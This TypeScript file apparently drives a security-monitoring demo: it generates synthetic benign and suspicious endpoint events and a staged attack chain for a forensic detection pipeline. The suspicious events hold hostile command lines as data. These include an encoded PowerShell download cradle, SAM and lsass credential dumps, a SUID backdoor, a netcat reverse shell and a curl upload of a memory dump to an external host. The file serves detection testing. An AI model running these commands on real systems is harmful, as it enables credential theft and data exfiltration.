import { ForensicEvent, EventType } from './types';
import { RuleEngine } from './ruleEngine';
import { ScoringEngine } from './scoringEngine';
import { evidencePipeline } from './evidencePipeline';
import { forensicDb } from './db';

const ruleEngine = new RuleEngine();
const scoringEngine = new ScoringEngine();

export class TelemetrySimulator {
  private isRunning: boolean = true;
  private intervalTimer: NodeJS.Timeout | null = null;

  constructor() {
    this.startSimulator();
  }

  public toggleSimulator(state?: boolean): boolean {
    if (state !== undefined) {
      this.isRunning = state;
    } else {
      this.isRunning = !this.isRunning;
    }
    return this.isRunning;
  }

  public getStatus(): boolean {
    return this.isRunning;
  }

  public startSimulator(): void {
    if (this.intervalTimer) clearInterval(this.intervalTimer);
    
    // Simulate incoming events every 4.5 seconds
    this.intervalTimer = setInterval(() => {
      if (this.isRunning) {
        this.generateRandomEvent();
      }
    }, 4500);
  }

  /**
   * Ingest an event through the pipeline (Rule Engine -> Scoring -> Anomaly -> Auto Preservation if Critical/High)
   */
  public ingestEvent(rawEvent: Partial<ForensicEvent>): { event: ForensicEvent; anomaly?: any } {
    const timestamp = rawEvent.timestamp || new Date().toISOString();
    const eventId = `EVT-${Math.floor(1000 + Math.random() * 9000)}-${Date.now().toString(36).slice(-3).toUpperCase()}`;
    
    const event: ForensicEvent = {
      id: rawEvent.id || eventId,
      host_id: rawEvent.host_id || 'WKSTN-4492',
      event_type: (rawEvent.event_type as EventType) || 'Process Launch',
      process_name: rawEvent.process_name || 'svchost.exe',
      parent_process_name: rawEvent.parent_process_name || 'services.exe',
      pid: rawEvent.pid || Math.floor(1000 + Math.random() * 8000),
      parent_pid: rawEvent.parent_pid || Math.floor(500 + Math.random() * 2000),
      user: rawEvent.user || 'SYSTEM',
      timestamp,
      metadata: rawEvent.metadata || {}
    };

    // 1. Evaluate Rule-based Anomaly Engine
    const match = ruleEngine.evaluateEvent(event);
    let createdAnomaly = null;

    if (match) {
      // 2. Compute Forensic Value Scoring
      const scoring = scoringEngine.computeForensicValue(match.anomalyScore, event.host_id);
      
      event.score = scoring.forensic_score;
      event.priority = scoring.priority_tier;

      const anomalyId = `ANM-${Math.floor(1000 + Math.random() * 9000)}-${event.host_id.slice(0, 3)}`;

      createdAnomaly = {
        id: anomalyId,
        event_id: event.id,
        host_id: event.host_id,
        event_type: event.event_type,
        detected_at: new Date().toISOString(),
        event_timestamp: event.timestamp,
        rule_id: match.matchedRule.id,
        rule_name: match.matchedRule.name,
        rule_description: match.matchedRule.description,
        mitre_id: match.matchedRule.mitre_id,
        anomaly_score: match.anomalyScore,
        asset_criticality: scoring.asset_criticality,
        forensic_score: scoring.forensic_score,
        priority_tier: scoring.priority_tier,
        explanation: match.explanation,
        status: 'Active' as const,
        feature_breakdown: match.featureBreakdown,
        attack_chain_nodes: [
          { id: '1', label: event.metadata.source_ip || '192.168.1.10', type: 'host' as const, details: 'Ingress Source' },
          { id: '2', label: event.parent_process_name || 'parent', type: 'process' as const, details: `PID ${event.parent_pid}` },
          { id: '3', label: event.process_name, type: 'process' as const, details: `PID ${event.pid}` },
          { id: '4', label: event.metadata.target_path || event.process_name, type: 'target' as const, details: 'Action Target', highlight: true }
        ],
        raw_payload_fragment: event.metadata.raw_payload || `[EVENT] Type: ${event.event_type} | Host: ${event.host_id} | User: ${event.user}\n[EXEC] ${event.process_name} PID: ${event.pid} Cmd: ${event.metadata.command_line || 'N/A'}`
      };

      forensicDb.anomalies.unshift(createdAnomaly);

      // Update host active anomaly count
      const asset = forensicDb.assets.find(a => a.host_id === event.host_id);
      if (asset) asset.active_anomalies += 1;

      // 3. Evidence Preservation Pipeline: Trigger auto-preservation if Critical or High
      if (scoring.priority_tier === 'Critical' || scoring.priority_tier === 'High') {
        evidencePipeline.preserveEvidence(createdAnomaly, event, 'Automated Trigger (Critical/High Tier)');
      }
    } else {
      // Benign event scoring
      event.score = Math.floor(5 + Math.random() * 25);
      event.priority = event.score > 20 ? 'Low' : 'Info';
    }

    // Insert into events list
    forensicDb.events.unshift(event);
    if (forensicDb.events.length > 500) {
      forensicDb.events.pop();
    }

    return { event, anomaly: createdAnomaly };
  }

  public generateRandomEvent(): void {
    const hosts = ['WKSTN-4492', 'SRV-PROD-09', 'SRV-DC-01', 'SRV-DB-MASTER', 'PROXY-EXT-02', 'WKSTN-2210'];
    const selectedHost = hosts[Math.floor(Math.random() * hosts.length)];
    
    // 80% benign events, 20% suspicious events
    const isSuspicious = Math.random() < 0.22;

    if (isSuspicious) {
      const suspiciousPool: Partial<ForensicEvent>[] = [
        {
          host_id: selectedHost,
          event_type: 'Process Launch',
          process_name: 'powershell.exe',
          parent_process_name: 'cmd.exe',
          user: 'CORP\\admin_svc',
          metadata: {
            command_line: 'powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALgAyADIAMAAuADEAMAAxAC4ANQAvAGIAZQBhAGMAbwBuACcAKQA=',
            raw_payload: `[POWERSHELL_SUSPICIOUS] Encoded base64 payload detected.\n[DECODE] IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.5/beacon')`
          }
        },
        {
          host_id: selectedHost,
          event_type: 'Failed Logon',
          process_name: 'sshd',
          parent_process_name: 'systemd',
          user: 'root',
          metadata: {
            source_ip: '185.220.101.5',
            destination_port: 22,
            raw_payload: `[SSH_FAILED_AUTH] User root from 185.220.101.5 repeated 14x in 5s`
          }
        },
        {
          host_id: selectedHost,
          event_type: 'File Access',
          process_name: 'rundll32.exe',
          parent_process_name: 'powershell.exe',
          user: 'SYSTEM',
          metadata: {
            target_path: 'C:\\Windows\\System32\\config\\SAM',
            command_line: 'rundll32.exe comsvcs.dll, MiniDump 7742 C:\\temp\\sam.dmp full',
            raw_payload: `[SAM_ACCESS] Target: C:\\Windows\\System32\\config\\SAM by PID 6204`
          }
        },
        {
          host_id: selectedHost,
          event_type: 'Network Connection',
          process_name: 'nc.exe',
          parent_process_name: 'cmd.exe',
          user: 'admin_jdoe',
          metadata: {
            destination_ip: '185.220.101.5',
            destination_port: 4444,
            raw_payload: `[REVERSE_SHELL_SYN] Outbound socket connection to 185.220.101.5:4444 ESTABLISHED`
          }
        }
      ];

      const item = suspiciousPool[Math.floor(Math.random() * suspiciousPool.length)];
      this.ingestEvent(item);
    } else {
      const benignPool: Partial<ForensicEvent>[] = [
        {
          host_id: selectedHost,
          event_type: 'Process Launch',
          process_name: 'git.exe',
          parent_process_name: 'code.exe',
          user: 'asmith',
          metadata: { command_line: 'git status --porcelain=2' }
        },
        {
          host_id: selectedHost,
          event_type: 'Network Connection',
          process_name: 'chrome.exe',
          parent_process_name: 'explorer.exe',
          user: 'SYSTEM',
          metadata: { destination_ip: '142.250.190.46', destination_port: 443 }
        },
        {
          host_id: selectedHost,
          event_type: 'File Access',
          process_name: 'node.exe',
          parent_process_name: 'npm',
          user: 'asmith',
          metadata: { target_path: '/usr/local/share/app/package.json' }
        },
        {
          host_id: selectedHost,
          event_type: 'Successful Logon',
          process_name: 'lsass.exe',
          parent_process_name: 'winlogon.exe',
          user: 'CORP\\asmith',
          metadata: { logon_type: 'Interactive' }
        }
      ];

      const item = benignPool[Math.floor(Math.random() * benignPool.length)];
      this.ingestEvent(item);
    }
  }

  /**
   * Execute the 4-step Attack Chain Demo Scenario
   * suspicious login -> privilege escalation -> file access -> data exfiltration
   */
  public async triggerAttackChainScenario(targetHost: string = 'SRV-PROD-09'): Promise<void> {
    // Step 1: Suspicious login from external IP
    this.ingestEvent({
      host_id: targetHost,
      event_type: 'Successful Logon',
      process_name: 'sshd',
      parent_process_name: 'systemd',
      user: 'CORP\\admin_svc',
      timestamp: new Date().toISOString(),
      metadata: {
        source_ip: '185.220.101.5',
        logon_type: 'RemoteInteractive',
        raw_payload: `[DEMO_ATTACK_STEP_1] Suspicious off-hours remote logon to ${targetHost} from unrated external IP 185.220.101.5.`
      }
    });

    // Step 2: Privilege Escalation
    setTimeout(() => {
      this.ingestEvent({
        host_id: targetHost,
        event_type: 'Privilege Escalation',
        process_name: 'sudo',
        parent_process_name: 'bash',
        user: 'CORP\\admin_svc',
        timestamp: new Date().toISOString(),
        metadata: {
          command_line: 'sudo -u root /bin/bash -c "chmod +s /tmp/backdoor_helper"',
          target_path: '/tmp/backdoor_helper',
          raw_payload: `[DEMO_ATTACK_STEP_2] SUID bit applied to /tmp/backdoor_helper by admin_svc granting root privileges.`
        }
      });
    }, 1200);

    // Step 3: Sensitive File Access & LSASS Dump
    setTimeout(() => {
      this.ingestEvent({
        host_id: targetHost,
        event_type: 'Process Injection',
        process_name: 'lsass.exe',
        parent_process_name: 'powershell.exe',
        user: 'root',
        timestamp: new Date().toISOString(),
        metadata: {
          command_line: 'procdump.exe -ma lsass.exe /tmp/lsass.dmp',
          target_path: 'C:\\Windows\\System32\\lsass.exe',
          memory_protection: 'PAGE_EXECUTE_READWRITE (0x40)',
          raw_payload: `[DEMO_ATTACK_STEP_3] Procdump extracted process memory from lsass.exe to /tmp/lsass.dmp.`
        }
      });
    }, 2400);

    // Step 4: High volume Data Exfiltration
    setTimeout(() => {
      this.ingestEvent({
        host_id: targetHost,
        event_type: 'Network Connection',
        process_name: 'curl',
        parent_process_name: 'bash',
        user: 'root',
        timestamp: new Date().toISOString(),
        metadata: {
          destination_ip: '185.220.101.5',
          destination_port: 4444,
          command_line: 'curl -X POST -F file=@/tmp/lsass.dmp https://185.220.101.5:4444/upload',
          raw_payload: `[DEMO_ATTACK_STEP_4] Exfiltrated 142MB memory dump to external command-and-control server.`
        }
      });
    }, 3600);
  }
}

export const simulator = new TelemetrySimulator();
